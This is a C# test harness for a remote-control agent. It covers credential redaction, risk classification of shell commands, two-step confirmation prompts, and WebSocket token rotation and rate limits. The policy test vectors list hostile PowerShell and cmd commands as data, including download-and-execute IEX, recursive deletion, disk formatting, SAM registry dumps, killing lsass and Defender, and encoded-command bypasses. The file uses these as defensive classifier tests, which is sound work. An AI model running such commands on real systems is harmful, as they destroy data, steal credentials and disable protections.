using System.Collections.Concurrent;
using System.Net;
using System.Net.WebSockets;
using System.Text;
using System.Text.Json;
using P2PRemote.Agent;
using P2PRemote.Crypto;
using P2PRemote.Host;
using P2PRemote.Session.Channel4;
using P2PRemote.Session.Security;

internal static class Program
{
    private static int _fail;
    private static int _pass;

    private static void Check(string name, bool ok, string detail)
    {
        if (ok) _pass++; else _fail++;
        Console.WriteLine($"[{(ok ? "PASS" : "FAIL")}] {name} :: {detail}");
    }

    private static async Task<int> Main()
    {
        Console.OutputEncoding = Encoding.UTF8;
        RedactionTests();
        PolicyTests();
        await TwoStepConfirmTestsAsync();
        await New01StaleLineTestsAsync();
        await WsRotationAndRateLimitTestsAsync();
        Console.WriteLine($"INDEP_R2_RESULT pass={_pass} fail={_fail}");
        return _fail == 0 ? 0 : 1;
    }

    // ===== NEW-04 / DEF-04 =====
    private static void RedactionTests()
    {
        (string Input, string Secret)[] leakCases =
        [
            ("curl -H \"Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig\" https://x", "eyJhbGciOiJIUzI1NiJ9"),
            ("curl -H \"Authorization: Basic dXNlcjpwYXNzd29yZA==\" https://x", "dXNlcjpwYXNzd29yZA"),
            ("cmdkey /add:host /user:u /pass:SuperSecret1", "SuperSecret1"),
            ("tool --password Secret123", "Secret123"),
            ("tool -Password \"Secret 123\"", "Secret 123"),
            ("tool -p ShortPass99", "ShortPass99"),
            ("tool --token=Tok123", "Tok123"),
            ("tool password SpaceSecret", "SpaceSecret"),
            ("$env:MY_TOKEN=EnvSecret123; echo hi", "EnvSecret123"),
            ("ConvertTo-SecureString \"PlainSecret\" -AsPlainText -Force", "PlainSecret"),
            ("tool --secret S3cr3t", "S3cr3t"),
            ("token: ColonToken", "ColonToken"),
            ("mysql -u root -pMyPassword123", "MyPassword123"),
            ("curl -u admin:BasicPwd99 https://x", "BasicPwd99"),
            ("curl --user admin:BasicPwd98 https://x", "BasicPwd98"),
            ("curl -H \"Authorization: Digest username=u, response=DigestResp99\" https://x", "DigestResp99"),
            ("sshpass -p SshPass77 ssh host", "SshPass77"),
            ("echo api_key=AKIA1234567890", "AKIA1234567890"),
            ("set PASSWORD=WinBatchPwd1", "WinBatchPwd1"),
        ];
        int leakCount = 0;
        foreach (var (input, secret) in leakCases)
        {
            string red = SensitiveDataRedactor.Redact(input);
            bool leaked = red.Contains(secret, StringComparison.Ordinal);
            if (leaked) { leakCount++; Console.WriteLine($"  LEAK: {input} => {red}"); }
        }
        Check("new04-redaction-all-19-cases", leakCount == 0, $"leaks={leakCount}/19");
        // 误伤反例：PowerShell -Path / -Process 不应被当 -p<secret>
        string harmless = "Get-ChildItem -path C:\\Windows -Process abc";
        string redH = SensitiveDataRedactor.Redact(harmless);
        Check("new04-no-false-positive-path-process", redH == harmless, redH);
        string idem = "curl -X POST -d '{\"idempotencyKey\":\"run-42-step-3\"}' http://127.0.0.1";
        Check("redact-idem-not-masked", SensitiveDataRedactor.Redact(idem).Contains("run-42-step-3"), SensitiveDataRedactor.Redact(idem));
        string auth = SensitiveDataRedactor.Redact("curl -H \"Authorization: Bearer tok_abcdefgh12345\" https://x");
        Check("redact-auth-mask-shape", auth.Contains("Authorization: ***") && !auth.Contains("Bearer"), auth);
    }

    // ===== NEW-02 / DEF-06 =====
    private static void PolicyTests()
    {
        var engine = new ExecPolicyEngine(new HostSettings());
        string b64Iex = Convert.ToBase64String(Encoding.Unicode.GetBytes("IEX 'calc'"));
        string b64Svc = Convert.ToBase64String(Encoding.Unicode.GetBytes("Set-Service -Name x -StartupType Disabled"));
        (string Cmd, string Expect)[] cases =
        [
            ("Remove-Item C:\\data -Recurse", "dangerous"),
            ("Remove-Item C:\\data -r -fo", "dangerous"),
            ("ri C:\\data -Recurse -Force", "dangerous"),
            ("del C:\\*.* /s /q", "dangerous"),
            ("rd C:\\data /s /q", "dangerous"),
            ("format.com C: /q", "dangerous"),
            ("IEX (New-Object Net.WebClient).DownloadString('http://x')", "dangerous"),
            ("$x = 'Set-' + 'Service'; & $x", "dangerous"),
            ("powershell -ExecutionPolicy Bypass -File C:\\a.ps1", "dangerous"),
            ("Stop-Process -Name lsass -Force", "dangerous"),
            ("Stop-Service WinDefend", "admin"),
            ("Set-Service -Name wuauserv -StartupType Disabled", "admin"),
            ("reg save HKLM\\SAM C:\\sam", "admin"),
            ("New-Item -Path HKLM:\\Software\\X -Force", "admin"),
            ("icacls C:\\data /grant Everyone:F", "admin"),
            ("Start-Process powershell -Verb RunAs", "admin"),
            ("Get-ChildItem C:\\Users", "normal"),
            ("echo hello", "normal"),
            ($"powershell -EncodedCommand {b64Iex}", "dangerous"),
            ($"powershell -e {b64Iex}", "dangerous"),
            ($"powershell -ec {b64Iex}", "dangerous"),
            ($"powershell -en {b64Iex}", "dangerous"),
            ($"powershell -enc {b64Iex}", "dangerous"),
            ($"powershell -enco {b64Iex}", "dangerous"),
            ($"powershell -encod {b64Iex}", "dangerous"),
            ($"powershell -encode {b64Iex}", "dangerous"),
            ($"powershell -encoded {b64Iex}", "dangerous"),
            ($"powershell -encodedc {b64Iex}", "dangerous"),
            ($"powershell -encodedcommand {b64Iex}", "dangerous"),
            ($"powershell -encoded {b64Svc}", "admin"),
            ($"powershell -enco {b64Svc}", "admin"),
            ($"powershell -ep bypass -encoded {b64Iex}", "dangerous"),
        ];
        int mismatch = 0;
        foreach (var (cmd, expect) in cases)
        {
            string actual = engine.ClassifyRisk(cmd);
            if (actual != expect)
            {
                mismatch++;
                Console.WriteLine($"  MISMATCH expect={expect} actual={actual} cmd={cmd}");
            }
        }
        Check("new02-policy-vectors-and-prefixes", mismatch == 0, $"mismatches={mismatch}/{cases.Length}");
    }

    // ===== NEW-05 two-step confirm =====
    private static async Task TwoStepConfirmTestsAsync()
    {
        HostConfirmRequest Make(string risk) => new("cf", "job", "ses", "powershell",
            "Remove-Item C:\\temp -Recurse -Force", null, "C:\\tmp", null, null, risk, "summary", "111111111", DateTimeOffset.UtcNow.AddSeconds(60));

        async Task<(HostConfirmDecision Decision, string Output)> RunAsync(string risk, string input)
        {
            var sw = new StringWriter();
            var prompt = new ConsoleHostConfirmPrompt(new StringReader(input), sw);
            var decision = await prompt.RequestConfirmationAsync(Make(risk), CancellationToken.None);
            return (decision, sw.ToString());
        }

        var normalY = await RunAsync("normal", "y\n");
        Check("two-step-normal-y-allowed", normalY.Decision == HostConfirmDecision.Allowed && !normalY.Output.Contains("步骤 ①/②"), $"decision={normalY.Decision}");
        var normalConfirm = await RunAsync("normal", "CONFIRM\n");
        Check("two-step-normal-confirm-not-allowed", normalConfirm.Decision == HostConfirmDecision.Rejected, $"decision={normalConfirm.Decision}");

        var dangerOk = await RunAsync("dangerous", "y\nCONFIRM\n");
        Check("new05-dangerous-y-confirm-allowed", dangerOk.Decision == HostConfirmDecision.Allowed &&
            dangerOk.Output.Contains("步骤 ①/②") && dangerOk.Output.Contains("步骤 ②/②") && dangerOk.Output.Contains("输入 CONFIRM"), $"decision={dangerOk.Decision}");

        var dangerLower = await RunAsync("dangerous", "y\nconfirm\n");
        Check("new05-dangerous-confirm-case-insensitive", dangerLower.Decision == HostConfirmDecision.Allowed, $"decision={dangerLower.Decision}");

        var dangerWrong = await RunAsync("dangerous", "y\nyes\n");
        Check("new05-dangerous-wrong-word-rejected", dangerWrong.Decision == HostConfirmDecision.Rejected, $"decision={dangerWrong.Decision}");

        var dangerStep1No = await RunAsync("dangerous", "n\n");
        Check("new05-dangerous-step1-reject", dangerStep1No.Decision == HostConfirmDecision.Rejected && !dangerStep1No.Output.Contains("步骤 ②/②"), $"decision={dangerStep1No.Decision}");

        var dangerEof = await RunAsync("dangerous", "y\n");
        Check("new05-dangerous-step2-eof-rejected", dangerEof.Decision == HostConfirmDecision.Rejected, $"decision={dangerEof.Decision}");

        var dangerBack = await RunAsync("dangerous", "y\nb\ny\nCONFIRM\n");
        Check("new05-dangerous-back-to-step1", dangerBack.Decision == HostConfirmDecision.Allowed && dangerBack.Output.Contains("已返回上一步"), $"decision={dangerBack.Decision}");

        var adminOk = await RunAsync("admin", "y\nCONFIRM\n");
        Check("new05-admin-y-confirm-allowed", adminOk.Decision == HostConfirmDecision.Allowed && adminOk.Output.Contains("管理员命令"), $"decision={adminOk.Decision}");

        // 管理员模式请求仍为单步
        var swAdmin = new StringWriter();
        var promptAdmin = new ConsoleHostConfirmPrompt(new StringReader("y\n"), swAdmin);
        var adminReqDecision = await promptAdmin.RequestAdminModeConfirmationAsync(new HostAdminConfirmRequest("ses", "111", "test", DateTimeOffset.UtcNow.AddSeconds(60)), CancellationToken.None);
        Check("two-step-admin-request-single-y", adminReqDecision == HostConfirmDecision.Allowed, $"decision={adminReqDecision}");
    }

    // ===== NEW-01 single reader / no stale swallow =====
    private sealed class BlockingLineReader : TextReader
    {
        private readonly BlockingCollection<string?> _lines = new();
        public void Push(string? line) => _lines.Add(line);
        public override string? ReadLine() => _lines.TryTake(out string? line, Timeout.Infinite) ? line : null;
    }

    private static async Task New01StaleLineTestsAsync()
    {
        var reader = new BlockingLineReader();
        var output = new StringWriter();
        var prompt = new ConsoleHostConfirmPrompt(reader, output);
        HostConfirmRequest Make() => new("cf", "job", "ses", "powershell", "echo hi", null, null, null, null, "normal", "summary", "111111111", DateTimeOffset.UtcNow.AddSeconds(60));

        // A: 等待确认 → 取消（读线程仍阻塞在 ReadLine）
        using var ctsA = new CancellationTokenSource();
        Task<HostConfirmDecision> taskA = prompt.RequestConfirmationAsync(Make(), ctsA.Token);
        await Task.Delay(150);
        ctsA.Cancel();
        HostConfirmDecision a = await taskA.WaitAsync(TimeSpan.FromSeconds(2));
        Check("new01-cancel-returns-timedout", a == HostConfirmDecision.TimedOut, $"A={a}");

        // 取消后迟到的旧输入应被丢弃，不吞下一次确认
        reader.Push("y");
        await Task.Delay(250);

        // B: 新确认，仅输入一次 y 即应允许
        Task<HostConfirmDecision> taskB = prompt.RequestConfirmationAsync(Make(), CancellationToken.None);
        await Task.Delay(150);
        reader.Push("y");
        HostConfirmDecision b;
        try
        {
            b = await taskB.WaitAsync(TimeSpan.FromSeconds(2));
        }
        catch (TimeoutException)
        {
            b = HostConfirmDecision.Rejected;
        }
        Check("new01-single-y-after-cancel-allowed", b == HostConfirmDecision.Allowed, $"B={b}");

        // C: 再验证一次正常拒绝（n）
        Task<HostConfirmDecision> taskC = prompt.RequestConfirmationAsync(Make(), CancellationToken.None);
        await Task.Delay(100);
        reader.Push("n");
        HostConfirmDecision c = await taskC.WaitAsync(TimeSpan.FromSeconds(2));
        Check("new01-next-reject-n", c == HostConfirmDecision.Rejected, $"C={c}");
    }

    // ===== NEW-03 WS rotation / rate limit =====
    private sealed class StubDirectory : IAccountDeviceDirectory
    {
        public Task<IReadOnlyList<AccountDeviceEntry>> GetDevicesAsync(CancellationToken ct = default) =>
            Task.FromResult<IReadOnlyList<AccountDeviceEntry>>(new[]
            {
                new AccountDeviceEntry { DeviceId = "111111111", IsCurrentDevice = true },
                new AccountDeviceEntry { DeviceId = "222222222" },
            });
    }

    private sealed class StubTransport : IAgentTransport
    {
        public Task<AgentTransportSession> ConnectAsync(string deviceId, CancellationToken ct = default) => throw new NotSupportedException();
        public ValueTask DisposeAsync() => ValueTask.CompletedTask;
    }

    private sealed class DeferredSink : IAgentEventSink
    {
        public IAgentEventSink? Target { get; set; }
        public void Publish(string eventName, string? sessionId, string? jobId, object data) => Target?.Publish(eventName, sessionId, jobId, data);
    }

    private static async Task<(AgentApiServer Server, AgentSessionPool Pool, AgentTokenStore Tokens, string Dir)> StartServerAsync(int rateLimit)
    {
        string dir = Path.Combine(Path.GetTempPath(), "indep-r2-ws-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        var settings = new AgentSettings
        {
            ListenHost = "127.0.0.1",
            ListenPort = 0,
            AllowedDeviceIds = ["222222222"],
            CurrentDeviceId = "111111111",
            RateLimitPerRequestMinute = rateLimit,
            AuditDirectory = Path.Combine(dir, "audit"),
        };
        var tokens = new AgentTokenStore(Path.Combine(dir, "token.dat"), new PassThroughProtector());
        var jobs = new JobStore();
        var audit = new ControllerAuditSink(settings.AuditDirectory);
        var sink = new DeferredSink();
        var pool = new AgentSessionPool(settings, new StubTransport(), new StubDirectory(), jobs, audit, sink);
        var server = new AgentApiServer(settings, tokens, new StubDirectory(), pool, jobs, audit);
        sink.Target = server;
        server.Start();
        await Task.CompletedTask;
        return (server, pool, tokens, dir);
    }

    private static async Task WsRotationAndRateLimitTestsAsync()
    {
        // 1) token 轮换踢出既有 WS
        var (server, pool, tokens, dir) = await StartServerAsync(1000);
        try
        {
            string oldToken = tokens.CurrentToken!;
            using var ws = new ClientWebSocket();
            ws.Options.SetRequestHeader("Authorization", $"Bearer {oldToken}");
            await ws.ConnectAsync(new Uri($"ws://127.0.0.1:{server.Port}/v1/events"), CancellationToken.None);
            await Task.Delay(300); // 等待服务端完成 RegisterWsClient（避免测试竞态）
            string newToken = server.RotateToken();
            server.Publish("job.finished", "ses_x", "job_x", new { state = "exited" });
            using var cts = new CancellationTokenSource(2000);
            bool gotEvent = false;
            WebSocketCloseStatus? closeStatus = null;
            var buf = new byte[8192];
            try
            {
                while (true)
                {
                    var res = await ws.ReceiveAsync(buf, cts.Token);
                    if (res.MessageType == WebSocketMessageType.Close)
                    {
                        closeStatus = res.CloseStatus;
                        break;
                    }
                    string text = Encoding.UTF8.GetString(buf, 0, res.Count);
                    if (text.Contains("job.finished") && text.Contains("job_x")) gotEvent = true;
                }
            }
            catch (OperationCanceledException) { }
            catch (WebSocketException) { }
            Check("new03-rotation-kicks-existing-ws", !gotEvent && closeStatus == (WebSocketCloseStatus)4001,
                $"gotEvent={gotEvent} closeStatus={(closeStatus is null ? "null" : ((int)closeStatus.Value).ToString())}");

            using var http = new HttpClient();
            using var reqOld = new HttpRequestMessage(HttpMethod.Get, $"http://127.0.0.1:{server.Port}/v1/health");
            reqOld.Headers.Add("Authorization", $"Bearer {oldToken}");
            using var respOld = await http.SendAsync(reqOld);
            using var reqNew = new HttpRequestMessage(HttpMethod.Get, $"http://127.0.0.1:{server.Port}/v1/health");
            reqNew.Headers.Add("Authorization", $"Bearer {newToken}");
            using var respNew = await http.SendAsync(reqNew);
            Check("new03-rotation-http-old-401-new-200", (int)respOld.StatusCode == 401 && (int)respNew.StatusCode == 200,
                $"old={(int)respOld.StatusCode} new={(int)respNew.StatusCode}");
        }
        finally
        {
            await server.DisposeAsync();
            await pool.DisposeAsync();
            try { Directory.Delete(dir, true); } catch { }
        }

        // 2) WS 升级接入限流（RateLimitPerRequestMinute=2：前 2 次 WS 成功，第 3 次 429）
        var (server2, pool2, tokens2, dir2) = await StartServerAsync(2);
        try
        {
            string tok = tokens2.CurrentToken!;
            async Task<string> OpenWsAsync()
            {
                using var tcp = new System.Net.Sockets.TcpClient();
                await tcp.ConnectAsync(IPAddress.Loopback, server2.Port);
                var stream = tcp.GetStream();
                string req = $"GET /v1/events HTTP/1.1\r\nHost: 127.0.0.1:{server2.Port}\r\nAuthorization: Bearer {tok}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n";
                await stream.WriteAsync(Encoding.ASCII.GetBytes(req));
                await stream.FlushAsync();
                using var reader = new StreamReader(stream, Encoding.ASCII, leaveOpen: true);
                string? line = await reader.ReadLineAsync().WaitAsync(TimeSpan.FromSeconds(3));
                return line ?? "";
            }
            string s1 = await OpenWsAsync();
            string s2 = await OpenWsAsync();
            string s3 = await OpenWsAsync();
            Check("new03-ws-upgrade-rate-limited", s1.Contains("101") && s2.Contains("101") && s3.Contains("429"),
                $"s1={s1} s2={s2} s3={s3}");
        }
        finally
        {
            await server2.DisposeAsync();
            await pool2.DisposeAsync();
            try { Directory.Delete(dir2, true); } catch { }
        }
    }
}
